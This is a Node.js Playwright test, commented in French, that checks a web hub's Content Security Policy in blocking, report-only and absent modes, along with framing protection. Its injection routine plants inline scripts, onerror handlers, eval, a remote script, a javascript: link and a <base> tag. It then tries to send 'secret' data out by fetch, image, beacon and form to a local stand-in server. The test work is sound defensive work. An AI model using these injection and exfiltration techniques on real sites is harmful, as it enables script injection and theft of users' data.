// Politique de sécurité de contenu (CSP) du hub C, audit F-09, dans un vrai navigateur (Chromium).
// Lancé par c/rtkc-hub/tools/verif_csp.py (make -C c/rtkc-hub verif-csp), qui démarre sur
// 127.0.0.1 le hub Rust et deux hubs C (mode « rapport seulement » par défaut, mode bloquant) :
//   CSP_HUB_RUST, CSP_HUB_RAPPORT, CSP_HUB_BLOQUANT : adresses des trois hubs ;
//   CSP_ADMIN_PASSWORD : mot de passe du compte admin du banc (tiré au hasard, jamais affiché) ;
//   CSP_BASE : une base présente dans les trois hubs ; CSP_CAPTURES : dossier de captures (facultatif).
// Vérifie :
//   1. mode bloquant : chaque page (/, /rover, /aide, /help, /vie-privee) chargée, et le back-office
//      parcouru écran par écran et onglet par onglet, sans AUCUNE violation de la politique ;
//   2. mode bloquant : une injection (script en ligne, gestionnaire onerror, eval, script d'un autre
//      serveur, lien javascript:, style, police d'un autre serveur, envoi de données dehors, <base>)
//      est refusée ;
//   3. mode rapport : la même injection passe (rien n'est bloqué) mais elle est signalée ;
//   4. hub Rust : la même injection passe sans rien signaler (état décrit par F-09) ;
//   5. hub C, dans les deux modes : la page ne se laisse pas mettre en cadre par un autre site ;
//   6. les tuiles de la carte reçoivent l'origine du hub comme référent, rien de plus.
// Aucune requête ne sort de la machine : tout autre serveur que les hubs est simulé ou refusé.
const fs = require('fs'), path = require('path'), http = require('http'), assert = require('assert');
// Playwright complet, ou « playwright-core » seul avec le Chrome de la machine (CSP_CHROME : CI).
let chromium;
try { ({ chromium } = require('playwright')); } catch { ({ chromium } = require('playwright-core')); }

const HUBS = { rust: process.env.CSP_HUB_RUST, rapport: process.env.CSP_HUB_RAPPORT, bloquant: process.env.CSP_HUB_BLOQUANT };
const PASSWORD = process.env.CSP_ADMIN_PASSWORD || '', BASE = process.env.CSP_BASE || '';
const CAPTURES = process.env.CSP_CAPTURES || '';
for (const [k, v] of Object.entries(HUBS)) assert(/^http:\/\/127\.0\.0\.1:\d+$/.test(v || ''), `adresse du hub ${k} absente (lancer par verif_csp.py)`);
assert(PASSWORD, 'CSP_ADMIN_PASSWORD absent');
if (CAPTURES) fs.mkdirSync(CAPTURES, { recursive: true });

const PAGES = ['/', '/rover', '/aide', '/help', '/vie-privee'];
// Une vraie police servie par « l'autre site » : sans la politique, elle se chargerait.
const POLICE = fs.readFileSync(path.join(__dirname, '..', 'crates', 'charte', 'polices', 'BricolageGrotesque-variable.ttf'));
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
let checks = 0;
const failures = [];
function check(ok, what, detail) {
  checks++;
  if (!ok) { failures.push(what); console.log(`  ÉCHEC ${what}${detail === undefined ? '' : ' — ' + String(typeof detail === 'string' ? detail : JSON.stringify(detail)).slice(0, 600)}`); }
  return !!ok;
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/** Un « autre site » sur la machine : sert un script, reçoit ce qu'une injection tenterait d'envoyer,
 *  et une page qui met le hub en cadre. Garde la liste de ce qu'il a reçu. */
async function autreSite() {
  const recus = [];
  const srv = http.createServer((req, res) => {
    recus.push(`${req.method} ${req.url}`);
    const u = new URL(req.url, 'http://x');
    if (u.pathname === '/police.ttf') { res.writeHead(200, { 'content-type': 'font/ttf', 'access-control-allow-origin': '*' }); res.end(POLICE); return; }
    if (u.pathname === '/mal.js') { res.writeHead(200, { 'content-type': 'text/javascript', 'access-control-allow-origin': '*' }); res.end('window.__ext = 1;'); return; }
    if (u.pathname === '/cadre') { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); res.end(`<!doctype html><title>autre site</title><iframe id="f" src="${u.searchParams.get('u')}" width="600" height="400"></iframe>`); return; }
    res.writeHead(200, { 'content-type': 'image/png', 'access-control-allow-origin': '*' }); res.end(PNG);
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  return { origin: `http://127.0.0.1:${srv.address().port}`, recus, close: () => new Promise((r) => srv.close(r)) };
}

/** Page neuve sur un hub : violations relevées (événement securitypolicyviolation et console), toute
 *  requête hors des serveurs locaux simulée (tuiles) ou refusée. */
async function ouvrir(browser, hub, permis = []) {
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 900 }, locale: 'fr-FR' });
  const page = await ctx.newPage();
  const st = { violations: [], console: [], erreurs: [], dehors: [], tuiles: [], ws: [] };
  await ctx.exposeBinding('__cspNote', (_src, v) => { st.violations.push(v); });
  await ctx.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', (e) => {
      window.__cspNote({ directive: e.effectiveDirective, bloque: e.blockedURI, mode: e.disposition, page: location.pathname + location.hash, extrait: (e.sample || '').slice(0, 80) });
    });
  });
  page.on('console', (m) => { if (/Content Security Policy|Content-Security-Policy/i.test(m.text())) st.console.push(m.text().slice(0, 300)); });
  page.on('pageerror', (e) => st.erreurs.push(String(e).slice(0, 200)));
  page.on('websocket', (w) => st.ws.push(w.url().replace(/token=[^&]+/, 'token=<jeton>')));
  await ctx.route((u) => !u.href.startsWith(hub) && !permis.some((p) => u.href.startsWith(p)), async (route) => {
    const req = route.request(), u = new URL(req.url());
    if (u.protocol === 'data:' || u.protocol === 'blob:' || u.protocol === 'about:') return route.continue();
    if (u.hostname === 'tile.openstreetmap.org') {
      st.tuiles.push({ url: req.url(), referer: (await req.allHeaders()).referer || '' });
      return route.fulfill({ status: 200, contentType: 'image/png', body: PNG });
    }
    st.dehors.push(req.url());
    return route.abort();
  });
  return { ctx, page, st };
}

async function connecter(page, hub) {
  await page.goto(hub + '/', { waitUntil: 'load' });
  await page.waitForSelector('form[data-form=login]', { timeout: 20000 });
  await page.fill('form[data-form=login] input[name=username]', 'admin');
  await page.fill('form[data-form=login] input[name=password]', PASSWORD);
  await page.click('form[data-form=login] button');
  await page.waitForSelector('#nav a', { timeout: 20000 });
}

/** Adresses du back-office : le menu (NAV) et les onglets de page (pageTabs), lus dans la page servie. */
function adresses(source) {
  const out = new Set(['connexion']);
  const nav = source.slice(source.indexOf('const NAV = ['), source.indexOf('];', source.indexOf('const NAV = [')));
  for (const m of nav.matchAll(/\['([a-z]+(?:\/[a-z]+)?)', '/g)) out.add(m[1]);
  for (const m of source.matchAll(/pageTabs\(view, '([a-z/]+)', \[(.*?)\]\)?[,)]/g))
    for (const t of m[2].matchAll(/\['([a-z]+)', /g)) out.add(m[1] + '/' + t[1]);
  for (const t of ['bases', 'flux', 'ciel', 'signal']) out.add('monitoring/' + t);
  return [...out];
}

async function parcourir(page, hub, st) {
  const source = await (await page.request.get(hub + '/')).text();
  const liste = adresses(source);
  let ecrans = 0, onglets = 0;
  const poser = async () => { await sleep(350); };
  for (const a of liste) {
    await page.evaluate((h) => { location.hash = '#/' + h; }, a);
    await poser();
    ecrans++;
    // Onglets et sous-menus de l'écran : chacun est ouvert à son tour.
    const n = await page.locator('#view [role=tab], #view .subnav a').count();
    for (let i = 0; i < n; i++) {
      const t = page.locator('#view [role=tab], #view .subnav a').nth(i);
      if (!(await t.isVisible().catch(() => false))) continue;
      await t.click({ timeout: 2000 }).catch(() => {});
      await poser();
      onglets++;
    }
  }
  // Fiche d'une base : chaque onglet du tiroir.
  if (BASE) {
    await page.evaluate((b) => { location.hash = '#/bases/' + b; }, BASE);
    await sleep(800);
    const n = await page.locator('#drawer [role=tab]').count();
    check(n >= 3, 'fiche de la base : tiroir ouvert avec ses onglets', n);
    for (let i = 0; i < n; i++) {
      await page.locator('#drawer [role=tab]').nth(i).click({ timeout: 2000 }).catch(() => {});
      await poser();
      onglets++;
    }
    await page.evaluate((b) => { location.hash = '#/monitoring/' + b; }, BASE);
    await sleep(600);
  }
  // Carte (Leaflet, tuiles) et carte de couverture VBS (ECharts), chargées à la demande par la page.
  await page.evaluate(() => { location.hash = '#/carte'; });
  await page.waitForSelector('.leaflet-container', { timeout: 15000 }).catch(() => {});
  await sleep(1200);
  check(await page.locator('.leaflet-container').count() === 1, 'carte : Leaflet chargé depuis le hub et affiché');
  check(st.tuiles.length > 0, 'carte : tuiles demandées (serveur de tuiles simulé)', st.tuiles.length);
  // ECharts et les fonds de carte : chargés par les fonctions de la page elle-même (loadEcharts,
  // geoFile, avec leurs empreintes), puis une carte et un graphique dessinés avec une info-bulle.
  // (L'écran VBS › Couverture ne les charge que si le VBS est en service, ce que le banc n'a pas.)
  await page.evaluate(() => { location.hash = '#/vbs/couverture'; });
  await sleep(600);
  const ec = await page.evaluate(async () => {
    const e = await loadEcharts(), monde = await geoFile('monde.json');
    const el = document.createElement('div'); el.id = 'csp-echarts'; el.style.width = '600px'; el.style.height = '400px'; document.body.append(el);
    e.registerMap('csp-monde', monde);
    const c = e.init(el);
    c.setOption({ tooltip: { trigger: 'item' }, toolbox: { feature: { saveAsImage: {}, restore: {} } }, geo: { map: 'csp-monde', roam: true },
      series: [{ type: 'scatter', coordinateSystem: 'geo', data: [[2.4, 46.6, 1]] }, { type: 'pie', radius: 30, center: [60, 60], data: [{ name: 'a', value: 1 }, { name: 'b', value: 2 }] }] });
    c.dispatchAction({ type: 'showTip', seriesIndex: 1, dataIndex: 0 });
    await new Promise((ok) => setTimeout(ok, 600));
    return { version: e.version, dessine: !!el.querySelector('canvas, svg'), bulle: !!document.querySelector('#csp-echarts div[style*="position"]') };
  }).catch((e) => ({ erreur: String(e) }));
  check(ec.dessine && !ec.erreur, 'ECharts et fond de carte chargés depuis le hub (empreintes vérifiées), carte dessinée', ec);
  await page.evaluate(() => { const el = document.getElementById('csp-echarts'); if (el) el.remove(); });
  // Thème et langue (fichier de traduction relu sur le hub), fenêtre d'aide du clavier.
  for (const th of ['dark', 'light']) { await page.evaluate((t) => { try { localStorage.setItem('rtkc.theme', t); } catch { /* ignoré */ } }, th); await page.reload({ waitUntil: 'load' }); await sleep(500); }
  await page.evaluate(() => { try { localStorage.setItem('rtkc.lang', 'en'); } catch { /* ignoré */ } });
  await page.reload({ waitUntil: 'load' });
  await sleep(900);
  for (const a of ['apercu', 'bases', 'serveur/machine', 'stats/trafic']) { await page.evaluate((h) => { location.hash = '#/' + h; }, a); await poser(); ecrans++; }
  await page.evaluate(() => { try { localStorage.setItem('rtkc.lang', 'fr'); } catch { /* ignoré */ } });
  return { ecrans, onglets };
}

/** Ce qu'un attaquant ferait s'il arrivait à écrire dans la page. Rend ce qui a réussi. */
async function injecter(page, autre) {
  return page.evaluate(async (ext) => {
    const r = {};
    const attendre = (ms) => new Promise((ok) => setTimeout(ok, ms));
    // 1. Bloc <script> écrit dans la page.
    const s = document.createElement('script'); s.textContent = 'window.__inl = 1;'; document.head.appendChild(s);
    // 2. Gestionnaire en ligne (image cassée avec onerror), par innerHTML comme une injection HTML.
    const d = document.createElement('div'); d.innerHTML = '<img src="/inexistant-' + Date.now() + '" onerror="window.__evt = 1">'; document.body.appendChild(d);
    // 4. Script d'un autre serveur.
    await new Promise((ok) => { const x = document.createElement('script'); x.src = ext + '/mal.js'; x.onload = x.onerror = ok; document.head.appendChild(x); });
    // 5. Lien javascript:.
    const a = document.createElement('a'); a.href = 'javascript:void(window.__js = 1)'; document.body.appendChild(a); a.click();
    // 6. Feuille de style écrite dans la page, et feuille d'un autre serveur.
    const st = document.createElement('style'); st.textContent = '#csp-temoin { color: rgb(1, 2, 3) !important }'; document.head.appendChild(st);
    const t = document.createElement('p'); t.id = 'csp-temoin'; document.body.appendChild(t);
    // 6 bis. Police d'un autre serveur (seule celle du hub, /polices/, est permise : font-src 'self').
    try { const fo = new FontFace('Csp Ext', `url(${ext}/police.ttf)`); await fo.load(); r.police = fo.status === 'loaded' ? 1 : 0; } catch { r.police = 0; }
    // 7. Données envoyées dehors : fetch, image, balise, formulaire.
    try { await fetch(ext + '/vol-fetch?d=secret', { mode: 'no-cors' }); r.fetch = 1; } catch { /* refusé */ }
    await new Promise((ok) => { const i = new Image(); i.onload = () => { r.img = 1; ok(); }; i.onerror = ok; i.src = ext + '/vol-image?d=secret'; });
    try { navigator.sendBeacon(ext + '/vol-beacon', 'secret'); } catch { /* refusé */ }
    const f = document.createElement('form'); f.method = 'post'; f.action = ext + '/vol-formulaire'; f.target = 'csp-cible';
    const fr = document.createElement('iframe'); fr.name = 'csp-cible'; fr.hidden = true; document.body.appendChild(fr); document.body.appendChild(f); f.submit();
    // 8. <base> qui détournerait les adresses relatives de la page.
    const b = document.createElement('base'); b.href = ext + '/'; document.head.appendChild(b);
    r.base = new URL('x', document.baseURI).origin === ext ? 1 : 0;
    b.remove();
    await attendre(700);
    // 3. eval et Function : essayés ici, après une attente, c'est-à-dire par le code de la page et non
    // par la commande de l'outil d'essai (que le navigateur dispense de cette règle).
    try { (0, eval)('window.__eval = 1'); } catch { /* refusé */ }
    try { new Function('window.__fn = 1')(); } catch { /* refusé */ }
    try { setTimeout('window.__st = 1', 0); } catch { /* refusé */ }
    await attendre(100);
    r.st = window.__st ? 1 : 0;
    r.inl = window.__inl ? 1 : 0; r.evt = window.__evt ? 1 : 0; r.eval = window.__eval ? 1 : 0; r.fn = window.__fn ? 1 : 0;
    r.ext = window.__ext ? 1 : 0; r.js = window.__js ? 1 : 0;
    r.style = getComputedStyle(t).color === 'rgb(1, 2, 3)' ? 1 : 0;
    r.fetch = r.fetch || 0; r.img = r.img || 0;
    return r;
  }, autre.origin);
}
const TENTATIVES = ['inl', 'evt', 'eval', 'fn', 'st', 'ext', 'js', 'style', 'police', 'fetch', 'img', 'base'];
const NOMS = { inl: 'bloc <script> écrit dans la page', evt: 'gestionnaire onerror', eval: 'eval', fn: 'new Function', ext: 'script d\'un autre serveur',
  js: 'lien javascript:', style: 'bloc <style> écrit dans la page', police: 'police d\'un autre serveur', fetch: 'envoi par fetch vers un autre serveur', img: 'envoi par une image vers un autre serveur',
  st: 'setTimeout avec du texte', base: 'balise <base> vers un autre serveur' };

(async () => {
  const browser = await chromium.launch({
    args: ['--no-sandbox'],
    ...(process.env.CSP_CHROME ? { executablePath: process.env.CSP_CHROME } : {}),
  });
  const autre = await autreSite();
  try {
    // ---- 1. mode bloquant : aucune violation, page par page
    console.log('-- mode bloquant : chaque page, sans violation');
    for (const p of PAGES) {
      const { ctx, page, st } = await ouvrir(browser, HUBS.bloquant);
      const r = await page.goto(HUBS.bloquant + p, { waitUntil: 'load' });
      await sleep(p === '/rover' ? 2500 : 800);
      const h = r.headers();
      check(!!h['content-security-policy'] && !h['content-security-policy-report-only'], `${p} : politique bloquante reçue par le navigateur`);
      if (p === '/aide' || p === '/help') {
        // Le filtre du sommaire (seul gestionnaire en ligne du hub, permis par son empreinte) marche.
        const avant = await page.locator('nav a:visible').count();
        await page.fill('nav input[type=search]', 'zzzzzz-introuvable');
        const apres = await page.locator('nav a:visible').count();
        check(avant > 5 && apres === 0, `${p} : le filtre du sommaire fonctionne sous la politique bloquante`, { avant, apres });
        await page.fill('nav input[type=search]', '');
        // Le script de la page (sommaire qui suit la lecture) a tourné : IntersectionObserver marque un lien.
        // Un titre amené dans la bande que le script observe (entre 20 % et 30 % du haut de la fenêtre).
        await page.evaluate(() => { const l = [...document.querySelectorAll('nav a')][2], t = document.getElementById(l.getAttribute('href').slice(1)); window.scrollTo(0, t.getBoundingClientRect().top + window.scrollY - window.innerHeight * 0.25); });
        await sleep(500);
        check(await page.locator('nav a.on').count() >= 1, `${p} : le script de la page s'exécute (sommaire suivi)`);
      }
      if (p === '/rover') {
        // Service worker enregistré et fichiers de la page mis en cache par lui (sa propre politique).
        const sw = await page.evaluate(async () => { const reg = await Promise.race([navigator.serviceWorker.ready, new Promise((ok) => setTimeout(() => ok(null), 8000))]); if (!reg) return null; await new Promise((ok) => setTimeout(ok, 800)); const c = await caches.open('rover-v4'); return (await c.keys()).length; });
        check(sw !== null && sw >= 5, '/rover : service worker actif, fichiers de la page mis en cache', sw);
        check(await page.evaluate(() => document.querySelectorAll('link[rel=manifest]').length === 1), '/rover : manifeste déclaré');
      }
      if (p === '/') {
        // Police des titres de la charte, servie par le hub C lui-même : chargée sans violation.
        // Deux déclarations identiques (charte.css et le bloc des jetons recopié dans la page) : même adresse.
        const polices = await page.evaluate(async () => (await document.fonts.load('600 19px "Bricolage Grotesque"')).map((f) => f.status));
        check(polices.length >= 1 && polices.every((x) => x === 'loaded'), '/ : police des titres chargée depuis le hub (font-src \'self\')', polices);
      }
      if (p === '/vie-privee') check((await page.title()).length > 0 && await page.evaluate(() => getComputedStyle(document.body).maxWidth !== 'none'), '/vie-privee : le style de la page est appliqué');
      check(st.violations.length === 0 && st.console.length === 0, `${p} : aucune violation de la politique`, { violations: st.violations.slice(0, 5), console: st.console.slice(0, 3) });
      check(st.dehors.length === 0, `${p} : aucune requête vers un autre serveur`, st.dehors.slice(0, 5));
      if (CAPTURES) await page.screenshot({ path: path.join(CAPTURES, 'bloquant' + (p === '/' ? '-connexion' : p.replace(/\//g, '-')) + '.png') });
      await ctx.close();
    }

    // ---- 1 bis. mode bloquant : le back-office parcouru en entier
    console.log('-- mode bloquant : back-office parcouru (connexion par le formulaire)');
    {
      const { ctx, page, st } = await ouvrir(browser, HUBS.bloquant);
      await connecter(page, HUBS.bloquant);
      const { ecrans, onglets } = await parcourir(page, HUBS.bloquant, st);
      console.log(`   ${ecrans} écrans et ${onglets} onglets ouverts ; ${st.tuiles.length} tuile(s) demandée(s) ; WebSocket : ${st.ws.length}`);
      check(ecrans >= 30 && onglets >= 40, 'back-office : écrans et onglets parcourus', { ecrans, onglets });
      check(st.ws.some((u) => u.startsWith(HUBS.bloquant.replace('http', 'ws') + '/api/v1/ws')), 'back-office : WebSocket du hub ouverte (connect-src \'self\')', st.ws.slice(0, 3));
      const distinctes = [...new Set(st.violations.map((v) => `${v.directive} ${v.bloque} ${v.page} ${v.extrait}`))];
      check(st.violations.length === 0 && st.console.length === 0, 'back-office parcouru : aucune violation de la politique', { distinctes: distinctes.slice(0, 12), console: st.console.slice(0, 3) });
      check(st.dehors.length === 0, 'back-office parcouru : aucune requête vers un autre serveur que les tuiles', st.dehors.slice(0, 5));
      // 6. Les tuiles reçoivent l'origine du hub, jamais le chemin ni le fragment (exception voulue par la page).
      check(st.tuiles.length > 0 && st.tuiles.every((t) => t.referer === HUBS.bloquant + '/'), 'tuiles : référent réduit à l\'origine du hub', st.tuiles.slice(0, 2));
      if (CAPTURES) await page.screenshot({ path: path.join(CAPTURES, 'bloquant-back-office.png') });
      await ctx.close();
    }

    // ---- 2, 3, 4. injection : refusée en mode bloquant ; signalée en mode rapport ; libre sur le hub Rust
    console.log('-- injection de script et envoi de données dehors');
    for (const [nom, pages] of [['bloquant', ['/', '/aide', '/rover', '/vie-privee']], ['rapport', ['/']], ['rust', ['/']]]) {
      for (const p of pages) {
        const { ctx, page, st } = await ouvrir(browser, HUBS[nom], [autre.origin]);
        const n0 = autre.recus.length;
        if (p === '/') await connecter(page, HUBS[nom]); else { await page.goto(HUBS[nom] + p, { waitUntil: 'load' }); await sleep(500); }
        st.violations.length = 0;
        const r = await injecter(page, autre);
        await sleep(500);
        const reussies = TENTATIVES.filter((k) => r[k]), recus = autre.recus.slice(n0);
        if (nom === 'bloquant') {
          for (const k of TENTATIVES) check(!r[k], `hub C bloquant ${p} : ${NOMS[k]} refusé`, r);
          check(recus.length === 0, `hub C bloquant ${p} : l'autre serveur n'a rien reçu`, recus);
          const dirs = new Set(st.violations.map((v) => v.directive));
          for (const d of ['script-src-elem', 'script-src-attr', 'script-src', 'style-src-elem', 'font-src', 'connect-src', 'img-src', 'form-action', 'base-uri'])
            check(dirs.has(d), `hub C bloquant ${p} : violation de ${d} signalée au navigateur`, [...dirs]);
          check(st.violations.every((v) => v.mode === 'enforce'), `hub C bloquant ${p} : violations en mode bloquant`);
        } else if (nom === 'rapport') {
          check(reussies.length === TENTATIVES.length, 'hub C rapport : rien n\'est bloqué (toutes les tentatives passent)', r);
          for (const x of ['/mal.js', '/vol-fetch', '/vol-image', '/vol-beacon', '/vol-formulaire']) check(recus.some((y) => y.includes(x)), `hub C rapport : l'autre serveur a reçu ${x} (rien n'est bloqué)`, recus);
          const dirs = new Set(st.violations.map((v) => v.directive));
          for (const d of ['script-src-elem', 'script-src-attr', 'style-src-elem', 'font-src', 'connect-src', 'img-src', 'form-action', 'base-uri'])
            check(dirs.has(d), `hub C rapport : violation de ${d} signalée (sans blocage)`, [...dirs]);
          check(st.violations.length > 0 && st.violations.every((v) => v.mode === 'report'), 'hub C rapport : violations en mode rapport seulement');
        } else {
          check(reussies.length === TENTATIVES.length, 'hub Rust : toutes les tentatives passent (F-09 non corrigée dans le Rust)', r);
          for (const x of ['/mal.js', '/vol-fetch', '/vol-image', '/vol-beacon', '/vol-formulaire']) check(recus.some((y) => y.includes(x)), `hub Rust : l'autre serveur a reçu ${x}`, recus);
          check(st.violations.length === 0, 'hub Rust : rien n\'est signalé (aucune politique)', st.violations.slice(0, 3));
        }
        await ctx.close();
      }
    }

    // ---- 5. mise en cadre par un autre site
    console.log('-- mise en cadre par un autre site');
    for (const nom of ['bloquant', 'rapport', 'rust']) {
      for (const p of nom === 'rust' ? ['/'] : PAGES.concat(['/health'])) {
        const { ctx, page } = await ouvrir(browser, HUBS[nom], [autre.origin]);
        await page.goto(`${autre.origin}/cadre?u=${encodeURIComponent(HUBS[nom] + p)}`, { waitUntil: 'load' });
        await sleep(600);
        const f = page.frames().find((x) => x !== page.mainFrame());
        const url = f ? f.url() : '';
        const charge = url.startsWith(HUBS[nom]) && (await f.evaluate(() => document.documentElement.outerHTML.length).catch(() => 0)) > 200;
        if (nom === 'rust') check(charge, 'hub Rust : la page se laisse mettre en cadre (F-09 non corrigée dans le Rust)', url);
        else check(!charge, `hub C ${nom} ${p} : mise en cadre par un autre site refusée`, url);
        await ctx.close();
      }
    }

    // ---- 6. réglage dans le back-office : Système › Serveur › Sécurité (propre au hub C)
    console.log('-- réglage dans le back-office (Système › Serveur, onglet Sécurité)');
    const onglet = async (page) => {
      await page.evaluate(() => { location.hash = '#/serveur/securite'; });
      await page.waitForSelector('#hs-security h2', { timeout: 20000 });
      // La page a fini de se dessiner (un second rendu remettrait le formulaire à zéro).
      await page.waitForLoadState('networkidle', { timeout: 15000 }).catch(() => {});
      await sleep(800);
    };
    const servi = async (page, hub) => {
      const h = (await page.request.get(hub + '/')).headers();
      return h['content-security-policy'] ? 'bloquant' : h['content-security-policy-report-only'] ? 'rapport' : 'aucun';
    };
    {
      // Hub Rust : même page, routes absentes ; l'onglet le dit sans erreur.
      const { ctx, page, st } = await ouvrir(browser, HUBS.rust);
      await connecter(page, HUBS.rust);
      await onglet(page);
      check(await page.locator('#csp-rust').count() === 1, 'hub Rust : l\'onglet Sécurité dit « Disponible avec le hub C »');
      check(await page.locator('form[data-form=csp-mode]').count() === 0, 'hub Rust : pas de réglage proposé');
      check(st.erreurs.length === 0, 'hub Rust : onglet Sécurité sans erreur de script', st.erreurs);
      await ctx.close();
    }
    {
      const hub = HUBS.rapport;
      const { ctx, page, st } = await ouvrir(browser, hub);
      await connecter(page, hub);
      await onglet(page);
      const texte = async () => (await page.locator('#hs-security').innerText()).replace(/\s+/g, ' ');
      check(/Mode en vigueur : rapport seulement/i.test(await texte()), 'onglet Sécurité : mode en vigueur « rapport seulement »', (await texte()).slice(0, 200));
      check(/réglage de démarrage/.test(await texte()), 'onglet Sécurité : dit que le mode vient du démarrage tant que rien n\'est enregistré');
      const choix = page.locator('form[data-form=csp-mode] input[type=radio]');
      check(await choix.count() === 2 && await page.locator('form[data-form=csp-mode] input[value=rapport]').isChecked(),
        'onglet Sécurité : deux choix, « rapport seulement » coché par défaut');
      const libelles = await page.locator('form[data-form=csp-mode] label').allInnerTexts();
      check(libelles.filter((l) => /recommandé/.test(l)).length === 1 && /^Rapport seulement — recommandé pour commencer : .{20,}/.test(libelles[0].trim()),
        'onglet Sécurité : le choix recommandé est marqué, avec sa raison', libelles);
      check(await page.locator('#hs-security a[href="/aide#securite-des-pages"]').count() === 1, 'onglet Sécurité : lien vers l\'aide');
      // Le relevé montre ce que les tentatives d'injection de tout à l'heure ont fait signaler, sans adresse.
      const lignes = await page.locator('#csp-reports tbody tr').allInnerTexts();
      check(lignes.length > 0 && lignes.some((l) => /signalé/.test(l) && /autre site/.test(l)),
        'onglet Sécurité : le relevé liste les violations signalées en mode rapport', lignes.slice(0, 4));
      check(!/127\.0\.0\.1|https?:|mal\.js|vol-/.test(lignes.join(' ')), 'onglet Sécurité : aucune adresse dans le relevé', lignes.slice(0, 4));
      check(/182 jours \(6 mois\)/.test(await texte()) && !/183 jours/.test(await texte()), 'onglet Sécurité : la conservation (6 mois) est écrite');
      // L'aide a bien la section visée.
      const aide = await (await page.request.get(hub + '/aide')).text();
      check(/id="securite-des-pages"/.test(aide) && /Rapport seulement/.test(aide), 'aide : section « Sécurité des pages » présente');
      const help = await (await page.request.get(hub + '/help')).text();
      check(/id="page-security"/.test(help), 'help : section « Page security » présente');

      // Passage en mode bloquant depuis la page, sans redémarrage ; la page marche toujours.
      check(await servi(page, hub) === 'rapport', 'avant le réglage : mode rapport seulement servi');
      await page.check('form[data-form=csp-mode] input[value=bloquant]');
      await page.click('form[data-form=csp-mode] button');
      await page.waitForFunction(() => /Mode en vigueur : bloquant/i.test(document.querySelector('#hs-security').innerText.replace(/\s+/g, ' ')), null, { timeout: 15000 });
      check(/réglé ici/.test(await texte()), 'onglet Sécurité : mode « bloquant » enregistré et annoncé comme réglé ici');
      check(await servi(page, hub) === 'bloquant', 'après le réglage : mode bloquant servi tout de suite');
      const avant = st.violations.length;
      await page.reload({ waitUntil: 'load' });
      await page.waitForSelector('#nav a', { timeout: 20000 });
      await onglet(page);
      check(await page.locator('form[data-form=csp-mode] input[value=bloquant]').isChecked(), 'après rechargement : « bloquant » coché');
      const tentative = await page.evaluate(async () => {
        await null;
        const s = document.createElement('script'); s.textContent = 'window.__injecte = 1'; document.body.appendChild(s);
        return window.__injecte === 1;
      });
      check(tentative === false, 'mode bloquant réglé dans la page : un script injecté est refusé');
      await sleep(500);
      check(st.violations.length === avant + 1 && st.violations[avant].mode === 'enforce', 'mode bloquant réglé dans la page : seule la tentative est signalée, la page elle-même ne viole rien',
        st.violations.slice(avant, avant + 4));
      // Retour au mode recommandé.
      await page.check('form[data-form=csp-mode] input[value=rapport]');
      await page.click('form[data-form=csp-mode] button');
      await page.waitForFunction(() => /Mode en vigueur : rapport seulement/i.test(document.querySelector('#hs-security').innerText.replace(/\s+/g, ' ')), null, { timeout: 15000 });
      check(await servi(page, hub) === 'rapport', 'retour au mode rapport seulement, à chaud');
      check(st.erreurs.length === 0, 'onglet Sécurité : aucune erreur de script', st.erreurs);
      if (CAPTURES) await page.screenshot({ path: path.join(CAPTURES, 'serveur-securite.png'), fullPage: true });
      await ctx.close();
    }
  } finally {
    await autre.close();
    await browser.close();
  }
  if (failures.length) { console.log(`ÉCHEC : ${failures.length} vérification(s) sur ${checks}`); process.exit(1); }
  console.log(`PASS ${checks} vérifications dans le navigateur`);
})().catch((e) => { console.error('ERREUR', e); process.exit(2); });
